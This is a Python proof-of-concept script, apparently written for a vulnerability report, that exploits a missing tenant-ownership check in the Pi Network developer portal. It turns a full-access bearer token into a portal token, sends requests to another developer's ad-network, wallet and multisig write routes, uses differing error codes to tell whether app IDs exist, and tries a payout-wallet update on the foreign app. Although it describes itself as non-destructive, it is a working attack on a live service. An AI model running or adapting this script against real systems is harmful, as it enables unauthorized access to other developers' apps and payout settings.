#!/usr/bin/env python3
# Pi Developer Portal：跨租户写路由归属校验缺失（非破坏性探测）
# 用法: python3 probe.py <FULL_ACCESS_BEARER> <FOREIGN_APP_ID>
# 说明：只发空/无效载荷，不提交有效广告配置、不上传资产、不改任何第三方数据。
import sys, json, requests

API    = "https://api.minepi.com"
PORTAL = "https://socialchain.app"
HEAD   = {"Accept": "application/json"}

def mint_devportal_token(full_access):
    r = requests.post(f"{API}/api/apps/consent_sharing",
                      headers={"Authorization": f"Bearer {full_access}",
                               "Content-Type": "application/json", "w": "2"},
                      json={"app_slug": "devportal", "scopes": ["username", "roles"]},
                      timeout=30)
    r.raise_for_status()
    tok = r.json()["oauth"]["access_token"]          # <REDACTED> 不要把令牌写进报告
    me = requests.get(f"{API}/v2/me", headers={"Authorization": f"Bearer {tok}"}, timeout=30)
    print("[mint] token ok; /v2/me ->", me.status_code, (me.json() or {}).get("app_id"))
    return tok

def call(method, path, token, body=None):
    h = dict(HEAD); h["Authorization"] = f"Bearer {token}"
    if body is not None:
        h["Content-Type"] = "application/json"
    r = requests.request(method, PORTAL + path, headers=h,
                         data=json.dumps(body) if body is not None else None, timeout=30)
    print("%-4s %-72s -> %s %s" % (method, path, r.status_code, r.text[:180]))
    return r

if __name__ == "__main__":
    full_access, app_id = sys.argv[1], sys.argv[2]
    tok = mint_devportal_token(full_access)
    base = f"/portal/third_party_apps/{app_id}"

    print("\n== 1) 写路由：非属主请求应被 404 属主门拦下；实际进入业务校验层 ==")
    call("PUT",  base + "/ads_network_applications/update", tok, {})   # 400 missing_payout_wallet
    call("POST", base + "/ads_network_applications",        tok, {})   # 422 failed_to_submit_payout_wallet
    call("POST", base + "/wallets",                         tok, {})   # 400 can't be blank
    call("POST", base + "/wallets/application",             tok, {})   # 400 Bad Request
    call("POST", base + "/wallets/mainnet_application_compliance_details", tok, {})  # 400 application_not_found
    call("POST", base + "/wallets/submit_multisig_application",            tok, {})  # 500

    print("\n== 2) 对照组：同 app_id 的记录类路由（归属校验生效）应全部 404 app_not_found ==")
    for m, p in [("GET",  base),
                 ("PUT",  base + "/checklist"),
                 ("PUT",  base + "/pinet_details"),
                 ("PUT",  base + "/ecosystem_details"),
                 ("PUT",  base + "/sign_in_with_pi_config"),
                 ("POST", base + "/subscription_services"),
                 ("POST", base + "/apply_listing")]:
        call(m, p, tok, {} if m != "GET" else None)

    print("\n== 3) 存在性 oracle ==")
    call("PUT", base + "/ads_network_applications/update", tok, {})   # 真实但无申请 -> 400 no_application_to_update
    call("PUT", "/portal/third_party_apps/60a1b2c3d4e5f60718293a4b/ads_network_applications/update",
         tok, {})                                                      # 不存在 id -> 404 app_not_found

    print("\n== 4) 深化（可选，仍非破坏）：登记自己的 payout 钱包后再打 PUT ==")
    call("POST", "/portal/users/developer_external_wallet", tok,
         {"wallet_address": "0xc5EA6C1866f50B91DD705ACdBD3013577AaaFF6c"})
    call("PUT", base + "/ads_network_applications/update", tok,
         {"ethereum_wallet_address": "0xZZnothex"})                    # 400 ethereum_wallet_address_mismatch